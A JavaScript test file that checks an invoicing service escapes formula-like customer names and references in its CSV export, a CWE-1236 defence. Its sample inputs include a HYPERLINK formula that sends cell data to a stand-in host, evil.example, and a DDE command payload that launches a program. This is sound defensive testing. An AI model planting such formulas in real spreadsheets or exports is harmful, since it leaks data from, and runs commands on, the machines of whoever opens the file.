'use strict';
// CWE-1236 formula injection, ASVS 5.0 V1.2.10: a field that starts with '=', '+', '-', '@', a tab or a NUL is
// escaped (a leading single quote) so the accounting package shows it as text instead of evaluating it. The value
// must still be there after the escape; ordinary values are left as they are.
const test = require('node:test');
const assert = require('node:assert');
const { withService, invoice, parseCsv } = require('./_svc.js');

const DANGEROUS = /^[=+\-@\t\r\0]/;

test('formula-like names and references are exported as text', async () => {
  await withService(async ({ anna, api }) => {
    const values = [
      { customer_name: '=HYPERLINK("http://evil.example/?d="&A1,"Invoice")', customer_ref: '=1+1' },
      { customer_name: '+48 22 555 01 01 Sklep', customer_ref: "-2+3+cmd|' /C calc'!A0" },
      { customer_name: '@SUM(A1:A9)', customer_ref: '\t=1+2' },
      { customer_name: 'Zwykła Firma', customer_ref: 'K-100' },
    ];
    for (const v of values) assert.strictEqual((await api.create(anna.key, invoice(v))).status, 201);
    const res = await api.csv(anna.key);
    assert.strictEqual(res.status, 200, res.text);
    const rows = parseCsv(res.text).slice(1);
    assert.strictEqual(rows.length, values.length);
    rows.forEach((row, i) => {
      for (const [column, field] of [[4, 'customer_name'], [3, 'customer_ref']]) {
        const original = values[i][field];
        const cell = row[column];
        if (!DANGEROUS.test(original)) {
          assert.strictEqual(cell, original, `${field} ${JSON.stringify(original)} must be exported unchanged`);
          continue;
        }
        assert.ok(!DANGEROUS.test(cell), `${field} ${JSON.stringify(original)} was exported as ${JSON.stringify(cell)}, which a spreadsheet evaluates`);
        assert.ok(cell.endsWith(original) && cell.length <= original.length + 2, `${field} ${JSON.stringify(original)} lost its value: ${JSON.stringify(cell)}`);
      }
    });
    // The API itself still returns the values as they were entered.
    const list = await api.list(anna.key);
    assert.deepStrictEqual(list.json.items.map((x) => x.customer_name).reverse(), values.map((v) => v.customer_name));
  });
});
